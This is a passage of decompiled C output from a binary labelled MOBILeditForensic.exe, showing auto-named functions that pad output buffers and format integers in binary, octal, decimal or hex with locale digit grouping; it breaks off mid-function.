  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042c4d0;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042c4d0:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042c548;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042c548:
  plVar8 = FUN_1404393b0(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c5d0 | MOBILeditForensic.exe.c:687053] */
longlong *
FUN_14042c5d0(longlong *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             longlong *param_6)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined8 *puVar4;
  undefined1 *puVar5;
  int iVar6;
  ulonglong uVar7;
  longlong *plVar8;
  undefined1 *puVar9;
  char cVar10;
  int iVar11;
  undefined8 local_res8;
  
  iVar3 = *param_4;
  iVar11 = 0;
  cVar10 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar10 = param_5;
  }
  iVar6 = 0;
  if (param_3 < iVar3) {
    if (cVar10 != '\x01') {
      if (cVar10 == '\x02') {
        iVar6 = iVar3 - param_3;
      }
      else {
        iVar6 = 0;
        if (cVar10 == '\x03') {
          iVar6 = (iVar3 - param_3) / 2;
          iVar11 = (iVar3 - iVar6) - param_3;
        }
      }
      goto LAB_14042c640;
    }
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    iVar11 = iVar3 - param_3;
  }
  else {
LAB_14042c640:
    uVar7 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
    puVar1 = (undefined1 *)((longlong)param_4 + 0xf);
    if (0 < iVar6) {
      puVar9 = puVar1 + uVar7;
      puVar5 = puVar1;
      do {
        for (; puVar5 != puVar9; puVar5 = puVar5 + 1) {
          uVar2 = *puVar5;
          if ((ulonglong)param_2[3] < param_2[2] + 1) {
            (**(code **)*param_2)(param_2);
          }
          *(undefined1 *)(param_2[2] + param_2[1]) = uVar2;
          param_2[2] = param_2[2] + 1;
        }
        iVar6 = iVar6 + -1;
        puVar5 = puVar1;
      } while (0 < iVar6);
      goto LAB_14042c6b8;
    }
  }
  puVar9 = (undefined1 *)((longlong)param_4 + uVar7 + 0xf);
LAB_14042c6b8:
  plVar8 = FUN_140439600(param_6,&local_res8,param_2);
  puVar4 = (undefined8 *)*plVar8;
  for (; puVar1 = (undefined1 *)((longlong)param_4 + 0xf), 0 < iVar11; iVar11 = iVar11 + -1) {
    for (; puVar1 != puVar9; puVar1 = puVar1 + 1) {
      uVar2 = *puVar1;
      if ((ulonglong)puVar4[3] < puVar4[2] + 1) {
        (**(code **)*puVar4)(puVar4);
      }
      *(undefined1 *)(puVar4[2] + puVar4[1]) = uVar2;
      puVar4[2] = puVar4[2] + 1;
    }
  }
  *param_1 = (longlong)puVar4;
  return param_1;
}


/* [VA: 0x14042c740 | MOBILeditForensic.exe.c:687137] */
undefined8 *
FUN_14042c740(undefined8 *param_1,undefined8 *param_2,int param_3,int *param_4,char param_5,
             undefined8 *param_6)

{
  undefined1 uVar1;
  int iVar2;
  undefined1 *puVar3;
  int iVar4;
  undefined1 *puVar5;
  char cVar6;
  undefined1 *puVar7;
  ulonglong uVar8;
  int iVar9;
  
  iVar2 = *param_4;
  iVar9 = 0;
  cVar6 = *(char *)((longlong)param_4 + 9);
  if (*(char *)((longlong)param_4 + 9) == '\0') {
    cVar6 = param_5;
  }
  iVar4 = 0;
  if (param_3 < iVar2) {
    if (cVar6 == '\x01') {
      uVar8 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
      iVar9 = iVar2 - param_3;
      goto LAB_14042c81b;
    }
    if (cVar6 == '\x02') {
      iVar4 = iVar2 - param_3;
    }
    else {
      iVar4 = 0;
      if (cVar6 == '\x03') {
        iVar4 = (iVar2 - param_3) / 2;
        iVar9 = (iVar2 - iVar4) - param_3;
      }
    }
  }
  uVar8 = (ulonglong)*(byte *)((longlong)param_4 + 0xe);
  puVar5 = (undefined1 *)((longlong)param_4 + 0xf);
  if (0 < iVar4) {
    puVar3 = puVar5;
    do {
      for (; puVar3 != puVar5 + uVar8; puVar3 = puVar3 + 1) {
        uVar1 = *puVar3;
        if ((ulonglong)param_2[3] < param_2[2] + 1) {
          (**(code **)*param_2)(param_2);
        }
        *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
        param_2[2] = param_2[2] + 1;
      }
      iVar4 = iVar4 + -1;
      puVar3 = puVar5;
    } while (0 < iVar4);
  }
LAB_14042c81b:
  puVar7 = (undefined1 *)((longlong)param_4 + 0xf);
  puVar3 = (undefined1 *)param_6[2];
  for (puVar5 = (undefined1 *)*param_6; puVar5 != puVar3; puVar5 = puVar5 + 1) {
    uVar1 = *puVar5;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
  }
  if (0 < iVar9) {
    puVar5 = puVar7;
    do {
      for (; puVar5 != puVar7 + uVar8; puVar5 = puVar5 + 1) {
        uVar1 = *puVar5;
        if ((ulonglong)param_2[3] < param_2[2] + 1) {
          (**(code **)*param_2)(param_2);
        }
        *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
        param_2[2] = param_2[2] + 1;
      }
      iVar9 = iVar9 + -1;
      puVar5 = puVar7;
    } while (0 < iVar9);
  }
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x14042c900 | MOBILeditForensic.exe.c:687228] */
longlong *
FUN_14042c900(longlong *param_1,undefined8 *param_2,byte param_3,int *param_4,longlong param_5)

{
  char *******pppppppcVar1;
  char cVar2;
  char *******pppppppcVar3;
  _Locimp *p_Var4;
  facet *pfVar5;
  undefined8 *puVar6;
  char *******pppppppcVar7;
  longlong lVar8;
  int iVar9;
  char *****pppppcVar10;
  ulonglong uVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  undefined1 auStackY_1c8 [32];
  byte local_198 [8];
  byte local_190 [8];
  char local_188 [4];
  int local_184 [3];
  char *****local_178;
  undefined8 uStack_170;
  int local_168 [4];
  char ******local_158;
  _Locimp *p_Stack_150;
  int local_148;
  char ****local_138 [2];
  char *****local_128;
  int *local_120;
  byte *local_118;
  char *****local_110;
  char *local_108;
  int *local_100;
  int *local_f8;
  char ****local_f0;
  char *******local_e8;
  longlong *local_e0;
  char *******local_d8;
  undefined8 uStack_d0;
  longlong local_c8;
  ulonglong uStack_c0;
  char *******local_b8;
  undefined8 uStack_b0;
  longlong local_a8;
  ulonglong uStack_a0;
  char ****local_98 [8];
  undefined1 local_57 [15];
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_1c8;
  iVar13 = 0;
  cVar2 = (char)param_4[2];
  local_198[0] = param_3;
  if (cVar2 == 'c') {
    if (0x7f < param_3) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("integral cannot be stored in char");
    }
    *(undefined1 *)((longlong)param_4 + 0xb) = 0;
    local_b8 = *(char ********)param_4;
    uStack_b0 = *(undefined8 *)(param_4 + 2);
    local_a8 = CONCAT44(local_a8._4_4_,param_4[4]);
    local_190[0] = param_3;
    if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
      local_148 = param_4[4];
      local_158 = (char ******)local_b8;
      p_Stack_150 = (_Locimp *)uStack_b0;
      FUN_14042c900(param_1,param_2,param_3,(int *)&local_158,param_5);
      return param_1;
    }
    local_178 = (char *****)local_190;
    uStack_170 = 1;
    p_Stack_150 = (_Locimp *)0x1;
    local_158 = (char ******)local_178;
    FUN_140423f80(param_1,param_2,(longlong *)&local_158,(int *)&local_b8);
    return param_1;
  }
  if (*(char *)((longlong)param_4 + 10) == '\0') {
    *(undefined1 *)((longlong)param_4 + 10) = 2;
  }
  iVar9 = 10;
  iVar12 = 2;
  if (cVar2 == 'B') {
LAB_14042ca11:
    iVar9 = 2;
  }
  else if (cVar2 == 'X') {
LAB_14042ca03:
    iVar9 = 0x10;
  }
  else {
    if (cVar2 == 'b') goto LAB_14042ca11;
    if (cVar2 == 'o') {
      iVar9 = 8;
    }
    else if (cVar2 == 'x') goto LAB_14042ca03;
  }
  FUN_140427200((longlong *)&local_158,local_98,(longlong)local_57,(ulonglong)param_3,iVar9);
  local_138[0] = (char ****)local_98;
  local_184[0] = (int)local_158 - (int)local_138[0];
  if (*(char *)((longlong)param_4 + 10) != '\x02') {
    local_184[0] = local_184[0] + 1;
  }
  if ((char)param_4[2] == 'X') {
    for (pppppcVar10 = local_98; (char ******)pppppcVar10 != local_158;
        pppppcVar10 = (char *****)((longlong)pppppcVar10 + 1)) {
      if ((byte)(*(char *)pppppcVar10 + 0x9fU) < 0x1a) {
        *(char *)pppppcVar10 = *(char *)pppppcVar10 + -0x20;
      }
    }
  }
  local_178 = (char *****)0x0;
  uStack_170 = 0;
  if (*(char *)((longlong)param_4 + 0xb) != '\0') {
    cVar2 = (char)param_4[2];
    if (cVar2 == 'B') {
      local_178 = (char *****)&DAT_141cf0f50;
LAB_14042cb07:
      uStack_170 = 2;
    }
    else {
      if (cVar2 == 'X') {
        local_178 = (char *****)&DAT_141cf0f58;
        goto LAB_14042cb07;
      }
      if (cVar2 == 'b') {
        local_178 = (char *****)&DAT_141cf0f4c;
        goto LAB_14042cb07;
      }
      if (cVar2 == 'o') {
        if (local_198[0] == 0) goto LAB_14042cab9;
        local_178 = (char *****)&DAT_1418febb0;
        uStack_170 = 1;
        iVar12 = 1;
      }
      else {
        if (cVar2 == 'x') {
          local_178 = (char *****)&DAT_141cf0f54;
          goto LAB_14042cb07;
        }
LAB_14042cab9:
        local_178 = (char *****)0x0;
        uStack_170 = 0;
        iVar12 = 0;
      }
    }
    local_184[0] = local_184[0] + iVar12;
  }
  local_168[0] = 0;
  uStack_d0 = 0;
  local_c8 = 0;
  uStack_c0 = 0xf;
  local_d8 = (char *******)0x0;
  if ((char)param_4[3] != '\0') {
    if (param_5 == 0) {
      p_Var4 = std::locale::_Init(true);
      p_Stack_150 = p_Var4;
    }
    else {
      p_Var4 = *(_Locimp **)(param_5 + 8);
      p_Stack_150 = p_Var4;
      (**(code **)(*(longlong *)p_Var4 + 8))(p_Var4);
    }
    pfVar5 = FUN_1404336d0((longlong)&local_158);
    (**(code **)(*(longlong *)pfVar5 + 0x28))(pfVar5,&local_b8);
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
      if ((0xfff < uStack_c0 + 1) &&
         (pppppppcVar7 = (char *******)local_d8[-1],
         (char *)0x1f < (char *)((longlong)local_d8 + (-8 - (longlong)pppppppcVar7)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppcVar7);
    }
    local_d8 = local_b8;
    uStack_d0 = uStack_b0;
    local_c8 = local_a8;
    uStack_c0 = uStack_a0;
    local_a8 = 0;
    uStack_a0 = 0xf;
    local_b8 = (char *******)((ulonglong)local_b8 & 0xffffffffffffff00);
    if ((p_Var4 != (_Locimp *)0x0) &&
       (puVar6 = (undefined8 *)(**(code **)(*(longlong *)p_Var4 + 0x10))(p_Var4),
       puVar6 != (undefined8 *)0x0)) {
      (**(code **)*puVar6)(puVar6,1);
    }
    pppppppcVar7 = (char *******)&local_d8;
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
    }
    uVar11 = (longlong)local_158 - (longlong)local_138[0];
    if ((local_c8 != 0) && (uVar14 = (ulonglong)*(char *)pppppppcVar7, uVar14 < uVar11)) {
      pppppppcVar1 = (char *******)((longlong)pppppppcVar7 + local_c8);
      do {
        uVar11 = uVar11 - (longlong)(char)uVar14;
        iVar13 = iVar13 + 1;
        pppppppcVar3 = (char *******)((longlong)pppppppcVar7 + 1);
        if ((char *******)((longlong)pppppppcVar7 + 1) == pppppppcVar1) {
          pppppppcVar3 = pppppppcVar7;
        }
        pppppppcVar7 = pppppppcVar3;
        uVar14 = (ulonglong)*(char *)pppppppcVar7;
      } while (uVar14 < uVar11);
    }
    local_184[0] = local_184[0] + iVar13;
    local_168[0] = iVar13;
  }
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_188[0] = '\0';
  }
  else {
    local_188[0] = '\x01';
  }
  local_128 = (char *****)local_158;
  local_118 = local_198;
  local_110 = (char *****)&local_178;
  local_108 = local_188;
  local_100 = local_184;
  local_f8 = local_168;
  local_f0 = (char ****)local_138;
  local_e8 = (char *******)&local_d8;
  local_e0 = &param_5;
  local_120 = param_4;
  if (local_188[0] == '\0') {
    FUN_14042c010(param_1,param_2,local_184[0],param_4,'\x02',(longlong *)&local_128);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042cd1f;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  else {
    FUN_140438d40((longlong *)&local_128,param_1,param_2);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042cd1f;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  if (0x1f < lVar8 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_14042cd1f:
  thunk_FUN_140e3676c(pppppppcVar7);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x14042cdb0 | MOBILeditForensic.exe.c:687489] */
longlong *
FUN_14042cdb0(longlong *param_1,undefined8 *param_2,uint param_3,int *param_4,longlong param_5)

{
  char *******pppppppcVar1;
  char cVar2;
  char *****pppppcVar3;
  char *******pppppppcVar4;
  _Locimp *p_Var5;
  facet *pfVar6;
  undefined8 *puVar7;
  char *******pppppppcVar8;
  longlong lVar9;
  uint uVar10;
  ulonglong uVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  undefined1 auStackY_1b8 [32];
  byte local_188 [8];
  char local_180 [4];
  int local_17c;
  char *****local_178;
  undefined8 uStack_170;
  uint local_168 [2];
  int local_160 [2];
  char *****local_158 [2];
  char ******local_148;
  _Locimp *p_Stack_140;
  int local_138;
  char *****local_128;
  int *local_120;
  uint *local_118;
  char *****local_110;
  char *local_108;
  int *local_100;
  int *local_f8;
  char *****local_f0;
  char *******local_e8;
  longlong *local_e0;
  char *******local_d8;
  undefined8 uStack_d0;
  longlong local_c8;
  ulonglong uStack_c0;
  char *******local_b8;
  undefined8 uStack_b0;
  longlong local_a8;
  ulonglong uStack_a0;
  undefined1 local_98 [65];
  undefined1 local_57 [15];
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_1b8;
  iVar13 = 0;
  cVar2 = (char)param_4[2];
  local_168[0] = param_3;
  if (cVar2 == 'c') {
    if (0xff < param_3 + 0x80) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("integral cannot be stored in char");
    }
    *(undefined1 *)((longlong)param_4 + 0xb) = 0;
    local_b8 = *(char ********)param_4;
    uStack_b0 = *(undefined8 *)(param_4 + 2);
    local_a8 = CONCAT44(local_a8._4_4_,param_4[4]);
    local_188[0] = (byte)param_3;
    if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
      local_138 = param_4[4];
      local_148 = (char ******)local_b8;
      p_Stack_140 = (_Locimp *)uStack_b0;
      FUN_14042c900(param_1,param_2,local_188[0],(int *)&local_148,param_5);
      return param_1;
    }
    local_178 = (char *****)local_188;
    uStack_170 = 1;
    p_Stack_140 = (_Locimp *)0x1;
    local_148 = (char ******)local_178;
    FUN_140423f80(param_1,param_2,(longlong *)&local_148,(int *)&local_b8);
    return param_1;
  }
  if (*(char *)((longlong)param_4 + 10) == '\0') {
    *(undefined1 *)((longlong)param_4 + 10) = 2;
  }
  uVar10 = 10;
  iVar12 = 2;
  if (cVar2 == 'B') {
LAB_14042cec3:
    uVar10 = 2;
  }
  else if (cVar2 == 'X') {
LAB_14042ceb5:
    uVar10 = 0x10;
  }
  else {
    if (cVar2 == 'b') goto LAB_14042cec3;
    if (cVar2 == 'o') {
      uVar10 = 8;
    }
    else if (cVar2 == 'x') goto LAB_14042ceb5;
  }
  FUN_140427420(&local_148,local_98,local_57,param_3,uVar10);
  local_158[0] = (char *****)local_98;
  local_17c = (int)local_148 - (int)local_158[0];
  if ((int)local_168[0] < 0) {
    local_158[0] = (char *****)(local_98 + 1);
  }
  else if (*(char *)((longlong)param_4 + 10) != '\x02') {
    local_17c = local_17c + 1;
  }
  pppppcVar3 = local_158[0];
  if ((char)param_4[2] == 'X') {
    for (; (char ******)pppppcVar3 != local_148; pppppcVar3 = (char *****)((longlong)pppppcVar3 + 1)
        ) {
      if ((byte)(*(char *)pppppcVar3 + 0x9fU) < 0x1a) {
        *(char *)pppppcVar3 = *(char *)pppppcVar3 + -0x20;
      }
    }
  }
  local_178 = (char *****)0x0;
  uStack_170 = 0;
  if (*(char *)((longlong)param_4 + 0xb) != '\0') {
    cVar2 = (char)param_4[2];
    if (cVar2 == 'B') {
      local_178 = (char *****)&DAT_141cf0f50;
LAB_14042cfbc:
      uStack_170 = 2;
    }
    else {
      if (cVar2 == 'X') {
        local_178 = (char *****)&DAT_141cf0f58;
        goto LAB_14042cfbc;
      }
      if (cVar2 == 'b') {
        local_178 = (char *****)&DAT_141cf0f4c;
        goto LAB_14042cfbc;
      }
      if (cVar2 == 'o') {
        if (local_168[0] == 0) goto LAB_14042cf71;
        local_178 = (char *****)&DAT_1418febb0;
        uStack_170 = 1;
        iVar12 = 1;
      }
      else {
        if (cVar2 == 'x') {
          local_178 = (char *****)&DAT_141cf0f54;
          goto LAB_14042cfbc;
        }
LAB_14042cf71:
        local_178 = (char *****)0x0;
        uStack_170 = 0;
        iVar12 = 0;
      }
    }
    local_17c = local_17c + iVar12;
  }
  local_160[0] = 0;
  uStack_d0 = 0;
  local_c8 = 0;
  uStack_c0 = 0xf;
  local_d8 = (char *******)0x0;
  if ((char)param_4[3] != '\0') {
    if (param_5 == 0) {
      p_Var5 = std::locale::_Init(true);
      p_Stack_140 = p_Var5;
    }
    else {
      p_Var5 = *(_Locimp **)(param_5 + 8);
      p_Stack_140 = p_Var5;
      (**(code **)(*(longlong *)p_Var5 + 8))(p_Var5);
    }
    pfVar6 = FUN_1404336d0((longlong)&local_148);
    (**(code **)(*(longlong *)pfVar6 + 0x28))(pfVar6,&local_b8);
    if (0xf < uStack_c0) {
      pppppppcVar8 = local_d8;
      if ((0xfff < uStack_c0 + 1) &&
         (pppppppcVar8 = (char *******)local_d8[-1],
         (char *)0x1f < (char *)((longlong)local_d8 + (-8 - (longlong)pppppppcVar8)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppcVar8);
    }
    local_d8 = local_b8;
    uStack_d0 = uStack_b0;
    local_c8 = local_a8;
    uStack_c0 = uStack_a0;
    local_a8 = 0;
    uStack_a0 = 0xf;
    local_b8 = (char *******)((ulonglong)local_b8 & 0xffffffffffffff00);
    if ((p_Var5 != (_Locimp *)0x0) &&
       (puVar7 = (undefined8 *)(**(code **)(*(longlong *)p_Var5 + 0x10))(p_Var5),
       puVar7 != (undefined8 *)0x0)) {
      (**(code **)*puVar7)(puVar7,1);
    }
    pppppppcVar8 = (char *******)&local_d8;
    if (0xf < uStack_c0) {
      pppppppcVar8 = local_d8;
    }
    uVar11 = (longlong)local_148 - (longlong)local_158[0];
    if ((local_c8 != 0) && (uVar14 = (ulonglong)*(char *)pppppppcVar8, uVar14 < uVar11)) {
      pppppppcVar1 = (char *******)((longlong)pppppppcVar8 + local_c8);
      do {
        uVar11 = uVar11 - (longlong)(char)uVar14;
        iVar13 = iVar13 + 1;
        pppppppcVar4 = (char *******)((longlong)pppppppcVar8 + 1);
        if ((char *******)((longlong)pppppppcVar8 + 1) == pppppppcVar1) {
          pppppppcVar4 = pppppppcVar8;
        }
        pppppppcVar8 = pppppppcVar4;
        uVar14 = (ulonglong)*(char *)pppppppcVar8;
      } while (uVar14 < uVar11);
    }
    local_17c = local_17c + iVar13;
    local_160[0] = iVar13;
  }
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_180[0] = '\0';
  }
  else {
    local_180[0] = '\x01';
  }
  local_128 = (char *****)local_148;
  local_118 = local_168;
  local_110 = (char *****)&local_178;
  local_108 = local_180;
  local_100 = &local_17c;
  local_f8 = local_160;
  local_f0 = (char *****)local_158;
  local_e8 = (char *******)&local_d8;
  local_e0 = &param_5;
  local_120 = param_4;
  if (local_180[0] == '\0') {
    FUN_14042c180(param_1,param_2,local_17c,param_4,'\x02',(longlong *)&local_128);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar8 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042d1d0;
    pppppppcVar8 = (char *******)local_d8[-1];
    lVar9 = (longlong)local_d8 - (longlong)pppppppcVar8;
  }
  else {
    FUN_140438f50((longlong *)&local_128,param_1,param_2);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar8 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042d1d0;
    pppppppcVar8 = (char *******)local_d8[-1];
    lVar9 = (longlong)local_d8 - (longlong)pppppppcVar8;
  }
  if (0x1f < lVar9 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_14042d1d0:
  thunk_FUN_140e3676c(pppppppcVar8);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x14042d260 | MOBILeditForensic.exe.c:687754] */
longlong *
FUN_14042d260(longlong *param_1,undefined8 *param_2,uint param_3,int *param_4,longlong param_5)

{
  char *******pppppppcVar1;
  char cVar2;
  char *******pppppppcVar3;
  _Locimp *p_Var4;
  facet *pfVar5;
  undefined8 *puVar6;
  char *******pppppppcVar7;
  longlong lVar8;
  uint uVar9;
  char *****pppppcVar10;
  ulonglong uVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  undefined1 auStackY_1b8 [32];
  byte local_188 [8];
  char local_180 [4];
  int local_17c;
  char *****local_178;
  undefined8 uStack_170;
  int local_168 [2];
  uint local_160 [2];
  char ******local_158;
  _Locimp *p_Stack_150;
  int local_148;
  char ****local_138 [2];
  char *****local_128;
  int *local_120;
  uint *local_118;
  char *****local_110;
  char *local_108;
  int *local_100;
  int *local_f8;
  char ****local_f0;
  char *******local_e8;
  longlong *local_e0;
  char *******local_d8;
  undefined8 uStack_d0;
  longlong local_c8;
  ulonglong uStack_c0;
  char *******local_b8;
  undefined8 uStack_b0;
  longlong local_a8;
  ulonglong uStack_a0;
  char ****local_98 [8];
  undefined1 local_57 [15];
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_1b8;
  iVar13 = 0;
  cVar2 = (char)param_4[2];
  local_160[0] = param_3;
  if (cVar2 == 'c') {
    if (0x7f < param_3) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("integral cannot be stored in char");
    }
    *(undefined1 *)((longlong)param_4 + 0xb) = 0;
    local_b8 = *(char ********)param_4;
    uStack_b0 = *(undefined8 *)(param_4 + 2);
    local_a8 = CONCAT44(local_a8._4_4_,param_4[4]);
    local_188[0] = (byte)param_3;
    if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
      local_148 = param_4[4];
      local_158 = (char ******)local_b8;
      p_Stack_150 = (_Locimp *)uStack_b0;
      FUN_14042c900(param_1,param_2,local_188[0],(int *)&local_158,param_5);
      return param_1;
    }
    local_178 = (char *****)local_188;
    uStack_170 = 1;
    p_Stack_150 = (_Locimp *)0x1;
    local_158 = (char ******)local_178;
    FUN_140423f80(param_1,param_2,(longlong *)&local_158,(int *)&local_b8);
    return param_1;
  }
  if (*(char *)((longlong)param_4 + 10) == '\0') {
    *(undefined1 *)((longlong)param_4 + 10) = 2;
  }
  uVar9 = 10;
  iVar12 = 2;
  if (cVar2 == 'B') {
LAB_14042d36c:
    uVar9 = 2;
  }
  else if (cVar2 == 'X') {
LAB_14042d35e:
    uVar9 = 0x10;
  }
  else {
    if (cVar2 == 'b') goto LAB_14042d36c;
    if (cVar2 == 'o') {
      uVar9 = 8;
    }
    else if (cVar2 == 'x') goto LAB_14042d35e;
  }
  FUN_140427650((longlong *)&local_158,local_98,(longlong)local_57,(ulonglong)param_3,uVar9);
  local_138[0] = (char ****)local_98;
  local_17c = (int)local_158 - (int)local_138[0];
  if (*(char *)((longlong)param_4 + 10) != '\x02') {
    local_17c = local_17c + 1;
  }
  if ((char)param_4[2] == 'X') {
    for (pppppcVar10 = local_98; (char ******)pppppcVar10 != local_158;
        pppppcVar10 = (char *****)((longlong)pppppcVar10 + 1)) {
      if ((byte)(*(char *)pppppcVar10 + 0x9fU) < 0x1a) {
        *(char *)pppppcVar10 = *(char *)pppppcVar10 + -0x20;
      }
    }
  }
  local_178 = (char *****)0x0;
  uStack_170 = 0;
  if (*(char *)((longlong)param_4 + 0xb) != '\0') {
    cVar2 = (char)param_4[2];
    if (cVar2 == 'B') {
      local_178 = (char *****)&DAT_141cf0f50;
LAB_14042d457:
      uStack_170 = 2;
    }
    else {
      if (cVar2 == 'X') {
        local_178 = (char *****)&DAT_141cf0f58;
        goto LAB_14042d457;
      }
      if (cVar2 == 'b') {
        local_178 = (char *****)&DAT_141cf0f4c;
        goto LAB_14042d457;
      }
      if (cVar2 == 'o') {
        if (local_160[0] == 0) goto LAB_14042d40a;
        local_178 = (char *****)&DAT_1418febb0;
        uStack_170 = 1;
        iVar12 = 1;
      }
      else {
        if (cVar2 == 'x') {
          local_178 = (char *****)&DAT_141cf0f54;
          goto LAB_14042d457;
        }
LAB_14042d40a:
        local_178 = (char *****)0x0;
        uStack_170 = 0;
        iVar12 = 0;
      }
    }
    local_17c = local_17c + iVar12;
  }
  local_168[0] = 0;
  uStack_d0 = 0;
  local_c8 = 0;
  uStack_c0 = 0xf;
  local_d8 = (char *******)0x0;
  if ((char)param_4[3] != '\0') {
    if (param_5 == 0) {
      p_Var4 = std::locale::_Init(true);
      p_Stack_150 = p_Var4;
    }
    else {
      p_Var4 = *(_Locimp **)(param_5 + 8);
      p_Stack_150 = p_Var4;
      (**(code **)(*(longlong *)p_Var4 + 8))(p_Var4);
    }
    pfVar5 = FUN_1404336d0((longlong)&local_158);
    (**(code **)(*(longlong *)pfVar5 + 0x28))(pfVar5,&local_b8);
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
      if ((0xfff < uStack_c0 + 1) &&
         (pppppppcVar7 = (char *******)local_d8[-1],
         (char *)0x1f < (char *)((longlong)local_d8 + (-8 - (longlong)pppppppcVar7)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppcVar7);
    }
    local_d8 = local_b8;
    uStack_d0 = uStack_b0;
    local_c8 = local_a8;
    uStack_c0 = uStack_a0;
    local_a8 = 0;
    uStack_a0 = 0xf;
    local_b8 = (char *******)((ulonglong)local_b8 & 0xffffffffffffff00);
    if ((p_Var4 != (_Locimp *)0x0) &&
       (puVar6 = (undefined8 *)(**(code **)(*(longlong *)p_Var4 + 0x10))(p_Var4),
       puVar6 != (undefined8 *)0x0)) {
      (**(code **)*puVar6)(puVar6,1);
    }
    pppppppcVar7 = (char *******)&local_d8;
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
    }
    uVar11 = (longlong)local_158 - (longlong)local_138[0];
    if ((local_c8 != 0) && (uVar14 = (ulonglong)*(char *)pppppppcVar7, uVar14 < uVar11)) {
